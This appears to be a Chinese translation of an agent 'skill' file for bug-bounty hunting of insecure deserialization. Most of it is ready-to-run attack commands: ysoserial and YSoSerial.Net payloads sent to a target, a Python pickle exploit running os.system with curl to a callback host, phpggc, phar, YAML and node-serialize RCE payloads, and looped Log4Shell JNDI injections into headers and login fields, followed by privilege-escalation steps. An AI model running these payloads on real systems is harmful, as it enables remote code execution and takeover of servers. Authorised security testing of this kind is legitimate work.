---
name: hunt-deserialization
description: Hunt Insecure Deserialization — Java gadget chains (ysoserial), PHP object injection (phpggc), Python pickle RCE, .NET BinaryFormatter, Ruby Marshal.load, JNDI/Log4Shell. RCE via deserialization is almost always Critical. Use when target runs Java, PHP serialization, Python pickle, .NET, or Ruby on Rails.
sources: hackerone_public
report_count: 20
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-deserialization/SKILL.md](../../../../skills/hunt-deserialization/SKILL.md)

# HUNT-DESERIALIZATION — 不安全的反序列化

## 皇冠宝石目标

反序列化漏洞几乎总是 Critical——它们无需前置条件就直接导致 RCE。

**最高价值利用链：**

- **Java ysoserial gadget chain** — CommonsCollections、Spring、JNDI、Groovy gadget → 完整的 OS 命令执行
- **PHP 对象注入** — `__wakeup` / `__destruct` 魔术方法 → 写文件 / RCE
- **Python pickle** — `pickle.loads(attacker_data)` → `__reduce__` → `os.system('id')`
- **.NET BinaryFormatter** — TypeConfuseDelegate gadget chain → RCE
- **Ruby Marshal.load** — Gem::Requirement、Gem::Installer gadget → RCE
- **JNDI 注入** — Log4Shell 模式：`${jndi:ldap://attacker/a}` → 类加载 → RCE

---

## 攻击面信号

### 检测模式

```bash
# Java serialized objects start with AC ED 00 05 (hex) or rO0A (base64)
echo "rO0ABXQ=" | base64 -d | xxd | head -1  # shows: ac ed 00 05

# PHP serialization: O:8:"stdClass":0:{}
# Python pickle: starts with \x80\x04 (protocol 4) or \x80\x02

# Apache Shiro: rememberMe cookie present
curl -sI https://$TARGET/ | grep -i "Set-Cookie.*rememberMe"

# Log4j: test user-controlled fields for JNDI interpolation
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/a}' https://$TARGET/
```

### 头部 / Cookie 信号

```
Content-Type: application/x-java-serialized-object
Cookie containing rO0= prefix (Java base64 serialized)
Cookie: rememberMe= (Apache Shiro)
Cookie: _VIEWSTATE (ASP.NET ViewState without encryption)
Endpoints: /remoting/, /invoker/, /jmx-console/, /wls-wsat/
```

---

## 逐步漏洞挖掘方法论

### 阶段 1 — Java 反序列化（ysoserial）

```bash
# Install ysoserial
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar

# Generate OOB detection payload
java -jar ysoserial-all.jar CommonsCollections6 \
  'curl http://COLLAB_HOST/ysoserial' | base64 -w0

# Send as body or cookie
java -jar ysoserial-all.jar CommonsCollections6 'id > /tmp/pwned' | base64 | \
  curl -s https://$TARGET/wls-wsat/CoordinatorPortType \
    -H "Content-Type: application/x-java-serialized-object" \
    --data-binary @-

# Apache Shiro exploit (default AES key)
python3 shiro_exploit.py -u https://$TARGET/ -c "id"
```

### 阶段 2 — PHP 对象注入

```bash
# Find unserialize() calls in source
grep -r "unserialize(" --include="*.php" .

# Inject test: O:8:"stdClass":1:{s:4:"test";s:5:"value";}
# Send in cookie, POST param, or hidden form field
# If error changes → deserialization confirmed

# Craft gadget chain using phpggc
git clone https://github.com/ambionics/phpggc
php phpggc -l  # list chains
php phpggc Laravel/RCE5 system id | base64
```

### 阶段 3 — Python Pickle

```bash
# Generate OOB payload
python3 -c "
import pickle, os, base64
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
"

# Send as cookie or POST body
curl -s https://$TARGET/api/load-model \
  -H "Content-Type: application/octet-stream" \
  --data-binary @payload.pkl
```

### 阶段 3b — PHP phar://、Python YAML、Node 反序列化

- **PHP phar://（无需 `unserialize()` 调用）** — 对 `phar://` 路径调用任何文件系统函数（`file_exists`/`fopen`/`getimagesize`）都会反序列化归档元数据 -> 对象注入，代码中零 `unserialize()`。
  ```bash
  phpggc -p phar -o poly.jpg Monolog/RCE1 system id   # valid-image + phar polyglot
  # then reach  phar://uploads/poly.jpg/x  via any fs call
  ```
- **Python `yaml.load()`（CVE-2017-18342）** — 5.1 之前默认不安全：
  `!!python/object/apply:os.system ['curl http://$COLLAB/yaml']`
- **Node `node-serialize`（CVE-2017-5941）** — 任意传给 `unserialize()` 的字段中的 IIFE 标记：
  `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://$COLLAB/node')}()"}`

### 阶段 4 — .NET ViewState

```bash
# Check if ViewState is unsigned (MAC disabled)
# Look for __VIEWSTATE in HTML source without __VIEWSTATEMAC

# YSoSerial.Net
dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" -o base64
```

### 阶段 5 — Log4Shell / JNDI

```bash
# Test all user-controlled inputs
COLLAB="COLLAB_HOST"
for HEADER in "User-Agent" "X-Forwarded-For" "Referer" "X-Api-Version" "Accept-Language"; do
  curl -s https://$TARGET/ -H "$HEADER: \${jndi:dns://$COLLAB/$HEADER}" &
done

# Test POST body fields
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"username\": \"\${jndi:ldap://$COLLAB/a}\"}"
```

### 阶段 6 — Ruby Marshal

```bash
# Look for Marshal.load in source
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .

# Gem::Requirement gadget chain via marshalable objects
# Use ruby-advisory-db gadgets
```

---

## 利用链表

| 反序列化信号       | 链接到                       | 影响                  |
| ------------------ | ---------------------------- | --------------------- |
| 任意反序列化 RCE   | /etc/passwd + id 输出        | 证明任意命令执行      |
| 低权限用户 RCE     | 查找 SUID 二进制 / sudo 规则 | 权限提升 → root       |
| 盲 RCE（OOB 回调） | DNS 回调 → 确认执行          | 足以作为 Critical PoC |
| Log4Shell          | LDAP → JNDI → 类加载         | JVM 进程上的完整 RCE  |

---

## 自动化

```bash
# OOB listener
interactsh-client -v -n 5

# JNDI exploit kit
git clone https://github.com/pimps/JNDI-Exploit-Kit
```

---

## 验证

✅ 来自 COLLAB 主机的 DNS/HTTP 回调：确认盲反序列化
✅ 响应中的命令输出：确认完整 RCE

**严重性：** 几乎总是 **Critical**——具有服务端进程权限的 RCE。
